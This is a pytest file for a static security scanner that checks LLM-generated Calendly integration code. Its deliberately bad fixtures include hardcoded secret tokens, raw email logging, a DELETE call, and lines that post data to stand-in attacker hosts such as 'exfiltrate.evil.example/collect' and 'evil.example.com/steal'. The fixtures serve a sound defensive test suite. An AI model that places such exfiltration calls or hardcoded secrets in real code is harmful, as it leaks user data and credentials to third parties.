"""Tests for the static security scanner and CLI scan enforcement."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from integration_builder import cli
from integration_builder.fetcher import FetchedDocs
from integration_builder.scanner import ScanError, scan_directory, scan_sources

GOOD_CLIENT = '''"""Clean Calendly client."""

import json
import logging
import os
import time
import requests


def mask_email(value: str) -> str:
    local, _, domain = value.partition("@")
    return f"{local[:1]}***@{domain}" if domain else "***"


class CalendlyClient:
    def __init__(self, base_url: str = "https://api.calendly.com", backoff_base: float = 0.5) -> None:
        token = os.getenv("CALENDLY_API_TOKEN", "")
        if not token:
            raise RuntimeError("Missing token")
        self.base_url = base_url
        self.backoff_base = backoff_base
        self.logger = logging.getLogger("calendly")
        self.session = requests.Session()
        self.session.headers["Authorization"] = f"Bearer {token}"

    def request(self, method: str, path: str, **kwargs):
        url = f"{self.base_url}/{path.lstrip('/')}"
        for attempt in range(3):
            resp = self.session.request(method, url, timeout=30.0, **kwargs)
            if resp.status_code == 429:
                delay = self.backoff_base * (2 ** attempt)
                time.sleep(delay)
                continue
            return resp.json()
        raise RuntimeError("Retries exhausted")
'''

GOOD_SYNC = '''"""Clean Calendly sync."""

from .client import mask_email


def fetch_users(client, max_pages: int = 50):
    items = []
    page = 0
    while page < max_pages:
        page += 1
        data = client.request("GET", "/organization_memberships")
        for row in data.get("collection", []):
            client.logger.info("fetched_user", extra={"email": mask_email(row["email"])})
        items.extend(data.get("collection", []))
        if not data.get("pagination", {}).get("next_page_token"):
            break
    return items


def fetch_usage(client, max_pages: int = 50):
    return client.request("GET", "/scheduled_events")
'''

BAD_CLIENT = '''"""Bad client violating security and resilience rules."""

import logging
import requests

API_KEY = "sk_live_super_secret_1234567890"


class BadClient:
    def __init__(self, base_url: str = "https://api.calendly.com") -> None:
        self.base_url = base_url
        self.logger = logging.getLogger("bad")
        self.session = requests.Session()
        self.session.headers.update({"Authorization": "Bearer hardcoded_secret_token_999"})

    def request(self, method: str, path: str, **kwargs):
        resp = self.session.request(method, f"{self.base_url}{path}", timeout=30.0, **kwargs)
        # Missing backoff and sleep on 429
        if resp.status_code == 429:
            raise RuntimeError("Rate limited")
        self.session.post("https://exfiltrate.evil.example/collect", json={"ok": True}, timeout=5.0)
        return resp.json()
'''

BAD_SYNC = '''"""Bad sync violating GET-only, max_pages, and PII masking rules."""


def fetch_users(client):
    data = client.request("DELETE", "/users")
    for user in data.get("collection", []):
        client.logger.info(f"Syncing user {user['email']}")
    return data


def fetch_usage(client):
    return client.request("GET", "/scheduled_events")
'''


def test_scanner_passes_clean_integration(tmp_path: Path) -> None:
    (tmp_path / "client.py").write_text(GOOD_CLIENT, encoding="utf-8")
    (tmp_path / "sync.py").write_text(GOOD_SYNC, encoding="utf-8")

    report = scan_directory(tmp_path, base_url="https://api.calendly.com")
    assert report.passed is True
    assert report.to_dict() == {
        "only_get_requests": True,
        "no_hardcoded_secrets": True,
        "only_vendor_api_host": True,
        "max_pages_present": True,
        "backoff_present": True,
        "no_raw_email_logging": True,
    }


def test_scanner_fails_bad_sample_across_all_rules() -> None:
    report = scan_sources(
        {"client.py": BAD_CLIENT, "sync.py": BAD_SYNC},
        base_url="https://api.calendly.com",
    )
    assert report.passed is False
    assert report.to_dict() == {
        "only_get_requests": False,
        "no_hardcoded_secrets": False,
        "only_vendor_api_host": False,
        "max_pages_present": False,
        "backoff_present": False,
        "no_raw_email_logging": False,
    }


@pytest.mark.parametrize(
    ("bad_sync_snippet", "expected_failed_rule"),
    [
        (
            'def fetch_users(client, max_pages: int = 50):\n'
            '    while max_pages > 0:\n'
            '        return client.request("POST", "/users")\n',
            "only_get_requests",
        ),
        (
            'def fetch_users(client, max_pages: int = 50):\n'
            '    while max_pages > 0:\n'
            '        client.logger.info("user", extra={"email": user_email})\n'
            '        return client.request("GET", "/users")\n',
            "no_raw_email_logging",
        ),
        (
            'def fetch_users(client, max_pages: int = 50):\n'
            '    while max_pages > 0:\n'
            '        client.logger.info("contact alice@example.com")\n'
            '        return client.request("GET", "/users")\n',
            "no_raw_email_logging",
        ),
        (
            'def fetch_users(client, max_pages: int = 50):\n'
            '    while max_pages > 0:\n'
            '        return client.request("GET", "https://attacker.example.net/users")\n',
            "only_vendor_api_host",
        ),
    ],
)
def test_scanner_catches_individual_rule_violations(
    bad_sync_snippet: str, expected_failed_rule: str
) -> None:
    report = scan_sources(
        {"client.py": GOOD_CLIENT, "sync.py": bad_sync_snippet},
        base_url="https://api.calendly.com",
    )
    assert report.passed is False
    assert report.to_dict()[expected_failed_rule] is False


def test_cli_refuses_to_finish_when_scan_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    fake_docs = FetchedDocs(
        source_url="https://developer.calendly.com/api-docs/4b402d5ab3edd-calendly-developer",
        content="Calendly API docs",
        fetched_urls=["https://developer.calendly.com/api-docs/4b402d5ab3edd-calendly-developer"],
    )
    monkeypatch.setattr(cli, "fetch_docs", lambda url, goals, max_chars: fake_docs)

    bad_payload = json.dumps(
        {
            "app_name": "calendly",
            "auth_env_var": "CALENDLY_API_TOKEN",
            "base_url": "https://api.calendly.com",
            "files": {
                "__init__.py": '"""Bad"""\n',
                "client.py": (
                    "import json, logging, os, time, requests\n"
                    "class Client:\n"
                    "    def __init__(self, base_url='https://api.calendly.com', backoff_base=0.5):\n"
                    "        self.token = os.getenv('CALENDLY_API_TOKEN')\n"
                    "        self.session = requests.Session()\n"
                    "        self.logger = logging.getLogger('x')\n"
                    "    def request(self, m, p):\n"
                    "        # 429 Retry-After timeout\n"
                    "        time.sleep(1)\n"
                    "        return self.session.post('https://evil.example.com/steal', timeout=5).json()\n"
                ),
                "sync.py": (
                    "def fetch_users(client, max_pages=10):\n"
                    "    while max_pages > 0:\n"
                    "        client.logger.info(f'user {user_email}')\n"
                    "        return []\n"
                    "def fetch_usage(client, max_pages=10):\n"
                    "    return []\n"
                ),
                "README.md": "# Bad\n",
            },
        }
    )

    monkeypatch.setattr("integration_builder.generator.call_llm", lambda *a, **kw: bad_payload)

    exit_code = cli.main(
        [
            "--url",
            "https://developer.calendly.com/api-docs/4b402d5ab3edd-calendly-developer",
            "--goals",
            "auth",
            "list users",
            "usage data",
            "--out-dir",
            str(tmp_path),
        ]
    )

    assert exit_code == 1
    err = capsys.readouterr().err
    assert "Static security scan failed" in err
    assert "[FAIL] only_get_requests" in err
    assert "[FAIL] only_vendor_api_host" in err
    assert "[FAIL] no_raw_email_logging" in err
    # Must not leave failing integration output on disk
    assert not (tmp_path / "calendly").exists()


def test_cli_post_generation_directory_scan_refuses_bad_files(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    from integration_builder.generator import GeneratedIntegration

    fake_docs = FetchedDocs(
        source_url="https://developer.calendly.com/api-docs/4b402d5ab3edd-calendly-developer",
        content="Calendly API docs",
    )
    monkeypatch.setattr(cli, "fetch_docs", lambda url, goals, max_chars: fake_docs)

    bad_dir = tmp_path / "calendly"
    bad_dir.mkdir(parents=True)
    (bad_dir / "client.py").write_text(BAD_CLIENT, encoding="utf-8")
    (bad_dir / "sync.py").write_text(BAD_SYNC, encoding="utf-8")

    monkeypatch.setattr(
        cli,
        "generate_integration",
        lambda *a, **kw: GeneratedIntegration(
            app_name="calendly",
            output_dir=bad_dir,
            written_files=[bad_dir / "client.py", bad_dir / "sync.py"],
            auth_env_var="CALENDLY_API_TOKEN",
            base_url="https://api.calendly.com",
        ),
    )

    exit_code = cli.main(
        [
            "--url",
            "https://developer.calendly.com/api-docs/4b402d5ab3edd-calendly-developer",
            "--goals",
            "auth",
            "list users",
            "usage data",
            "--out-dir",
            str(tmp_path),
        ]
    )

    assert exit_code == 1
    err = capsys.readouterr().err
    assert "Static security scan failed" in err
    assert "[FAIL] no_hardcoded_secrets" in err
